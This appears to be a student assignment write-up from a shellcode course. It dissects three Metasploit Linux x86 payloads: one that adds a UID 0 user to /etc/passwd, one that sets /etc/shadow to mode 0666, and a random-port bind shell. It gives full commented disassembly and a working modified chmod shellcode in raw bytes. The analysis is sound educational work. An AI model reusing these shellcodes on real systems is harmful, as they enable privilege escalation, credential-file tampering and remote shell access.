# Assignment #5: MSF Payload Analysis
## Assignment
- Take up at least 3 shellcode samples created using msfpayload for linux/X86
- Use GDB/Ndisasm/Libemu to dissect the functionality of the shellcode
- Present your analysis

## General Strategy
All shellcodes are created with msfvenom but without applying an encoder. So Nullbytes are possible and the size calculation in our c program will fail.
In the following analysis we will use ndisasm to generate assembler code from the shellcode bytes und search for syscalls to devide the programm into several parts. This enables us to understand the program.

The available shellcodes can be listed with the following command:
```
root@nitrogen:~# msfvenom -l payloads | grep linux/x86
    linux/x86/adduser                                   Create a new user with UID 0
    linux/x86/chmod                                     Runs chmod on specified file with specified mode
    linux/x86/exec                                      Execute an arbitrary command
    linux/x86/meterpreter/bind_ipv6_tcp                 Inject the mettle server payload (staged). Listen for an IPv6 connection (Linux x86)
    linux/x86/meterpreter/bind_ipv6_tcp_uuid            Inject the mettle server payload (staged). Listen for an IPv6 connection with UUID Support (Linux x86)
[...]
```
We choose the following three for analysis:
1. adduser
2. chmod
3. shell_bind_tcp_random_port

## Shellcode #1 - adduser
The msfvenom option --list-options gives an information about the selected shellcode and its options:

```
root@nitrogen:~# msfvenom -p linux/x86/adduser --list-options
Options for payload/linux/x86/adduser:
=========================


       Name: Linux Add User
     Module: payload/linux/x86/adduser
   Platform: Linux
       Arch: x86
Needs Admin: Yes
 Total size: 97
       Rank: Normal

Provided by:
    skape <mmiller@hick.org>
    vlad902 <vlad902@gmail.com>
    spoonm <spoonm@no$email.com>

Basic options:
Name   Current Setting  Required  Description
----   ---------------  --------  -----------
PASS   metasploit       yes       The password for this user
SHELL  /bin/sh          no        The shell for this user
USER   metasploit       yes       The username to create

Description:
  Create a new user with UID 0
```

So this payload adds a new UID 0 user with username metasploit and passwaort metasploit in the default config. That is fine for us and we can generate the shellcode and directly pipe it to ndisasm:

```asm
root@nitrogen:~# msfvenom -p linux/x86/adduser -f raw | ndisasm -u -
[-] No platform was selected, choosing Msf::Module::Platform::Linux from the payload
[-] No arch selected, selecting arch: x86 from the payload
No encoder or badchars specified, outputting raw payload
Payload size: 97 bytes

00000000  31C9              xor ecx,ecx
00000002  89CB              mov ebx,ecx
00000004  6A46              push byte +0x46
00000006  58                pop eax
00000007  CD80              int 0x80
00000009  6A05              push byte +0x5
0000000B  58                pop eax
0000000C  31C9              xor ecx,ecx
0000000E  51                push ecx
0000000F  6873737764        push dword 0x64777373
00000014  682F2F7061        push dword 0x61702f2f
00000019  682F657463        push dword 0x6374652f
0000001E  89E3              mov ebx,esp
00000020  41                inc ecx
00000021  B504              mov ch,0x4
00000023  CD80              int 0x80
00000025  93                xchg eax,ebx
00000026  E828000000        call 0x53
0000002B  6D                insd
0000002C  657461            gs jz 0x90
0000002F  7370              jnc 0xa1
00000031  6C                insb
00000032  6F                outsd
00000033  69743A417A2F6449  imul esi,[edx+edi+0x41],dword 0x49642f7a
0000003B  736A              jnc 0xa7
0000003D  3470              xor al,0x70
0000003F  3449              xor al,0x49
00000041  52                push edx
00000042  633A              arpl [edx],di
00000044  303A              xor [edx],bh
00000046  303A              xor [edx],bh
00000048  3A2F              cmp ch,[edi]
0000004A  3A2F              cmp ch,[edi]
0000004C  62696E            bound ebp,[ecx+0x6e]
0000004F  2F                das
00000050  7368              jnc 0xba
00000052  0A598B            or bl,[ecx-0x75]
00000055  51                push ecx
00000056  FC                cld
00000057  6A04              push byte +0x4
00000059  58                pop eax
0000005A  CD80              int 0x80
0000005C  6A01              push byte +0x1
0000005E  58                pop eax
0000005F  CD80              int 0x80
```

In this dump we can identify four int 0x80 instructions and will devide the shellcode in this parts. The value of eax in this parts will give us the used syscall.

### First syscall - setreuid
The first value of eax is 70. A short grep tells us it is syscall setreuid:

```
sebi@slae:~$ cat /usr/include/i386-linux-gnu/asm/unistd_32.h | grep 70
#define __NR_setreuid 70
```

The man mage gives us the necessary information:

```
SETREUID(2)                           Linux Programmer's Manual                           SETREUID(2)

NAME
       setreuid, setregid - set real and/or effective user or group ID

SYNOPSIS
       #include <sys/types.h>
       #include <unistd.h>

       int setreuid(uid_t ruid, uid_t euid);
       int setregid(gid_t rgid, gid_t egid);

   Feature Test Macro Requirements for glibc (see feature_test_macros(7)):

       setreuid(), setregid():
           _BSD_SOURCE || _XOPEN_SOURCE >= 500 || _XOPEN_SOURCE && _XOPEN_SOURCE_EXTENDED

DESCRIPTION
       setreuid() sets real and effective user IDs of the calling process.
```

Our shellcode uses this syscall with the following parameters:

```asm
00000000  31C9              xor ecx,ecx		;ecx=0
00000002  89CB              mov ebx,ecx		;ebx=0
00000004  6A46              push byte +0x46	;70
00000006  58                pop eax		;eax=70 => syscal setreuid
00000007  CD80              int 0x80		;fire syscall
```

With this parameters setreuid sets the effective (ecx) and real (ebx) user id to 0. This can elevate the privileges.

### Second syscall - open
The second syscall has the ID 5, this is the open syscall for accessing files. The man page reveals the following signature:

```
       int open(const char *pathname, int flags);
       int open(const char *pathname, int flags, mode_t mode);
```
Our shellcode uses it with the following parameters:
```asm
00000009  6A05              push byte +0x5	;5
0000000B  58                pop eax		;eax=4 => syscall open
0000000C  31C9              xor ecx,ecx		;ecx=0
0000000E  51                push ecx		;0 = string terminator
0000000F  6873737764        push dword 0x64777373	;dwss
00000014  682F2F7061        push dword 0x61702f2f	;ap//
00000019  682F657463        push dword 0x6374652f	;cte/  => "/etc//passwd" on stack	
0000001E  89E3              mov ebx,esp		;Pointer to "/etc//passwd" is first parameter of open
00000020  41                inc ecx		;ecx=1
00000021  B504              mov ch,0x4		;ecx=1025 (flags)
00000023  CD80              int 0x80		;fire syscall => open file
```

The Pathname on stack and referenced by ebx is "/etc//passwd". The extra "/" is for length adjustment.

ECX holds the flags (0x00000401) they can be identified with "/usr/include/asm-generic/fcntl.h":

```
sebi@slae:~$ cat /usr/include/asm-generic/fcntl.h
[...]
#define O_ACCMODE	00000003
#define O_RDONLY	00000000
#define O_WRONLY	00000001
#define O_RDWR		00000002
#ifndef O_CREAT
#define O_CREAT		00000100	/* not fcntl */
#endif
#ifndef O_EXCL
#define O_EXCL		00000200	/* not fcntl */
#endif
#ifndef O_NOCTTY
#define O_NOCTTY	00000400	/* not fcntl */
#endif
#ifndef O_TRUNC
#define O_TRUNC		00001000	/* not fcntl */
#endif
[...]
```
 
So 0x00000401 is the combination of O_WRONLY (write only) and O_NOCTTY. The man page of write explains 0_NOCTTY:

```
       O_NOCTTY
              If pathname refers to a terminal device—see tty(4)—it will not become the process's controlling terminal even if the process does not have one.
```

After this syscall /etc/passwd is opened for writing and eax holds the file descriptor.

## Third syscall - write
The first instruction of this block saves the file descriptor returned from open in ebx. But then a CALL instruction jumps over a set of mysterious looking instructions directly into a memory position in an instruction:

```asm
00000025  93                xchg eax,ebx
00000026  E828000000        call 0x53
0000002B  6D                insd
0000002C  657461            gs jz 0x90
0000002F  7370              jnc 0xa1
00000031  6C                insb
00000032  6F                outsd
00000033  69743A417A2F6449  imul esi,[edx+edi+0x41],dword 0x49642f7a
0000003B  736A              jnc 0xa7
0000003D  3470              xor al,0x70
0000003F  3449              xor al,0x49
00000041  52                push edx
00000042  633A              arpl [edx],di
00000044  303A              xor [edx],bh
00000046  303A              xor [edx],bh
00000048  3A2F              cmp ch,[edi]
0000004A  3A2F              cmp ch,[edi]
0000004C  62696E            bound ebp,[ecx+0x6e]
0000004F  2F                das
00000050  7368              jnc 0xba
00000052  0A598B            or bl,[ecx-0x75]
00000055  51                push ecx
00000056  FC                cld
00000057  6A04              push byte +0x4
00000059  58                pop eax
0000005A  CD80              int 0x80
```

Interpreting this bypassed bytes as characters and not as instructions gives us an appropriate string:

```
6D65746173706C6F69743A417A2F6449736A3470344952633A303A303A3A2F3A2F62696E2F73680A
; "metasploit:Az/dIsj4p4IRc:0:0::/:/bin/sh"
```

This is obviously the string which should be added to /etc/passwd. To correct the following operation we need ndisasm to skip this ASCII part. This is possible with the -k parameter:

```asm
root@nitrogen:~# msfvenom -p linux/x86/adduser -f raw | ndisasm -k43,40 -u -
[...]
00000025  93                xchg eax,ebx	;ebx= file descriptor for /etc/passwd
00000026  E828000000        call 0x53	
;----
0000002B  skipping 0x28 bytes			; "metasploit:Az/dIsj4p4IRc:0:0::/:/bin/sh"
;----
00000053  59                pop ecx		;ecx= pointer to string
00000054  8B51FC            mov edx,[ecx-0x4]	;edx=0x28=length of string
;----
00000057  6A04              push byte +0x4	;4
00000059  58                pop eax		;eax=4 => syscall write
0000005A  CD80              int 0x80		;fire syscall => write to file
[...]
```

At this point eax reveals the used syscall: write (4) with the following signature:

```
ssize_t write(int fd, const void *buf, size_t count);
```

The parameters used for write are:
* fd = ebx (from open syscall)
* *buf = *ecx = Pointer to string
* count = edx = length of string

### Fourth syscall - exit

The last syscall is an old acquaintance. It is exit end exits the programm gracefully:

```
0000005C  6A01              push byte +0x1	;1
0000005E  58                pop eax		;eax=1 => syscall exit
0000005F  CD80              int 0x80		;fire syscall => exit programm
```


## Shellcode #2 - chmod

Here, too we look first on the options of the chmod shellcode:

```
root@nitrogen:~# msfvenom -p linux/x86/chmod --list-options
Options for payload/linux/x86/chmod:
=========================


       Name: Linux Chmod
     Module: payload/linux/x86/chmod
   Platform: Linux
       Arch: x86
Needs Admin: No
 Total size: 36
       Rank: Normal

Provided by:
    kris katterjohn <katterjohn@gmail.com>

Basic options:
Name  Current Setting  Required  Description
----  ---------------  --------  -----------
FILE  /etc/shadow      yes       Filename to chmod
MODE  0666             yes       File mode (octal)

Description:
  Runs chmod on specified file with specified mode
```

The default values of chmoding /etc/shadow to 0666 are fine for us, so lets use ndisasm to generate the assembler code:

```asm
root@nitrogen:~# msfvenom -p linux/x86/chmod -f raw | ndisasm -u -
[-] No platform was selected, choosing Msf::Module::Platform::Linux from the payload
[-] No arch selected, selecting arch: x86 from the payload
No encoder or badchars specified, outputting raw payload
Payload size: 36 bytes

00000000  99                cdq
00000001  6A0F              push byte +0xf
00000003  58                pop eax
00000004  52                push edx
00000005  E80C000000        call 0x16
0000000A  2F                das
0000000B  657463            gs jz 0x71
0000000E  2F                das
0000000F  7368              jnc 0x79
00000011  61                popa
00000012  646F              fs outsd
00000014  7700              ja 0x16
00000016  5B                pop ebx
00000017  68B6010000        push dword 0x1b6
0000001C  59                pop ecx
0000001D  CD80              int 0x80
0000001F  6A01              push byte +0x1
00000021  58                pop eax
00000022  CD80              int 0x80
```

This is a shorter shellcode and we see only two syscalls. In addition to it we recognize the same call-technique for jumping over a string. So we can tidy up the code:

```
00000000  99                cdq			;Convert Doubleword to Quadword (extends the sign bit of EAX into the EDX register) --> if eax pos/null --> edx=0
00000001  6A0F              push byte +0xf	;15
00000003  58                pop eax		;eax=15 => chmod syscall
00000004  52                push edx		;probably 0
00000005  E80C000000        call 0x16		;jump over string

2F6574632F736861646F7700
"/etc/shadow\0"

00000016  5B                pop ebx		;pointer to "/etc/shadow\0"
00000017  68B6010000        push dword 0x1b6	; 666_8 (chmod mode)
0000001C  59                pop ecx		; 666_8 (chmod mode)
0000001D  CD80              int 0x80		;run syscall

0000001F  6A01              push byte +0x1	; exit syscall
00000021  58                pop eax
00000022  CD80              int 0x80

```

This shellcode uses only the following two stages:
1. chmod (syscall 15) on /etc/shadow
2. exit (syscall 1)

The chmod syscall has the following signature:

```
int chmod(const char *pathname, mode_t mode);
```

The pathname is given as pointer to our skipped ASCII string in ebx and the mode is given in ecx (666).

Interesting is the first operation of the shellcode: cdq (Convert Doubleword to Quadword) extends the sign bit of EAX into the EDX register. If eax is positive or zero, edx will be zero, too. This is an interesting way of zero out an register. But in this case eax is not set before and edx is pushed onto the stack but seems not to be used. We will try the shellcode without this two instructions.

We generate a chmod shellcode for 777ing the file "testfile" and remove "cdq" and "push edx". The byte representation is:

```
\x6A\x0F\x58\xE8\x09\x00\x00\x00\x74\x65\x73\x74\x66\x69\x6C\x65\x00\x5B\x68\xFF\x01\x00\x00\x59\xCD\x80\x6A\x01\x58\xCD\x80
```

We proceed our standard steps of copying into the c programm, compiling and executing:

```
sebi@slae:~/05_chmod$ vim sctest.c 
sebi@slae:~/05_chmod$ gcc -fno-stack-protector -z execstack sctest.c -o chmod
sebi@slae:~/05_chmod$ ls -l
total 12
-rwxrwxr-x 1 sebi sebi 7476 Aug 22 12:28 chmod
-rw-rw-r-- 1 sebi sebi  301 Aug 22 12:28 sctest.c
-rw-rw-r-- 1 sebi sebi    0 Aug 22 12:25 testfile
sebi@slae:~/05_chmod$ ./chmod 
Shellcode Length: 5
sebi@slae:~/05_chmod$ ls -l 
total 12
-rwxrwxr-x 1 sebi sebi 7476 Aug 22 12:28 chmod
-rw-rw-r-- 1 sebi sebi  301 Aug 22 12:28 sctest.c
-rwxrwxrwx 1 sebi sebi    0 Aug 22 12:25 testfile
```

We can observe two things:
1. The length calculation of sctest.c is wrong (due to Nullbytes)
2. The access rights of "testfile" were changed :)

The modified shellcode works :)


## Shellcode #3 - shell_bind_tcp_random_port 
The third shellcode will be shell_bind_tcp_random_port, because it randomness sounds interesting. This shellcode needs no options so we can directly start with piping the bytes to ndisasm:

```asm
root@nitrogen:~# msfvenom -p linux/x86/shell_bind_tcp_random_port -f raw | ndisasm -u -
[-] No platform was selected, choosing Msf::Module::Platform::Linux from the payload
[-] No arch selected, selecting arch: x86 from the payload
No encoder or badchars specified, outputting raw payload
Payload size: 57 bytes

00000000  31DB              xor ebx,ebx
00000002  F7E3              mul ebx
00000004  B066              mov al,0x66
00000006  43                inc ebx
00000007  52                push edx
00000008  53                push ebx
00000009  6A02              push byte +0x2
0000000B  89E1              mov ecx,esp
0000000D  CD80              int 0x80
0000000F  52                push edx
00000010  50                push eax
00000011  89E1              mov ecx,esp
00000013  B066              mov al,0x66
00000015  B304              mov bl,0x4
00000017  CD80              int 0x80
00000019  B066              mov al,0x66
0000001B  43                inc ebx
0000001C  CD80              int 0x80
0000001E  59                pop ecx
0000001F  93                xchg eax,ebx
00000020  6A3F              push byte +0x3f
00000022  58                pop eax
00000023  CD80              int 0x80
00000025  49                dec ecx
00000026  79F8              jns 0x20
00000028  B00B              mov al,0xb
0000002A  682F2F7368        push dword 0x68732f2f
0000002F  682F62696E        push dword 0x6e69622f
00000034  89E3              mov ebx,esp
00000036  41                inc ecx
00000037  CD80              int 0x80
```

After deviding the code into the different syscalls and commenting it the functions becomes clear:

```asm
;SOCKET part
00000000  31DB              xor ebx,ebx			;ebx=0
00000002  F7E3              mul ebx			;eax=0, edx=0
00000004  B066              mov al,0x66			;102 -> syscall socketcall
00000006  43                inc ebx			;ebx=1 --> socket function=1 for SYS_SOCKET
00000007  52                push edx			;protocol=0 for IPPROTO_IP
00000008  53                push ebx			;type=1 for SOCK_STREAM
00000009  6A02              push byte +0x2		;domain=2 for AF_INET
0000000B  89E1              mov ecx,esp			;Pointer to arguments on stack in ecx
0000000D  CD80              int 0x80			;Run syscall 102 --> socket fd in eax

;no SYS_BIND part --> random port

;SYS_LISTEN part
0000000F  52                push edx			;0 for backlog
00000010  50                push eax			;sockfd
00000011  89E1              mov ecx,esp			;pointer to args
00000013  B066              mov al,0x66			;102 -> syscall socketcall
00000015  B304              mov bl,0x4			;socket function=4 for SYS_LISTEN
00000017  CD80              int 0x80			;run syscall 102 with listen

;SYS_ACCEPT part
00000019  B066              mov al,0x66			;102 -> syscall socketcall
0000001B  43                inc ebx			;socket function=5 for SYS_ACCEPT
0000001C  CD80              int 0x80			;run syscall for acceppt

;DUP2 part
0000001E  59                pop ecx			;ecx=file descriptor before accept
0000001F  93                xchg eax,ebx		;ebx=file descriptor after accept
00000020  6A3F              push byte +0x3f		;63
00000022  58                pop eax			;syscall=63 for dup2
00000023  CD80              int 0x80			;run syscall
00000025  49                dec ecx			;loop
00000026  79F8              jns 0x20			;loop

;EXECVE part
00000028  B00B              mov al,0xb			;syscall=11 for execve
0000002A  682F2F7368        push dword 0x68732f2f	;"hs//"	
0000002F  682F62696E        push dword 0x6e69622f	;"nib/" -->"bin//sh" in reverse
00000034  89E3              mov ebx,esp			;position of string on stack
00000036  41                inc ecx			;
00000037  CD80              int 0x80			;run syscall execve for sh
```

It has a very huge analogy to our bind shellcode in the first assignment (so please look there for explanation), with one difference: There is no SYS_BIND part. Skipping this and directly going to SYS_LISTEN seems to randomly select a port.

All files can be found in the [repository](https://github.com/blauerbatzen/SLAE/tree/master/05_analysis).
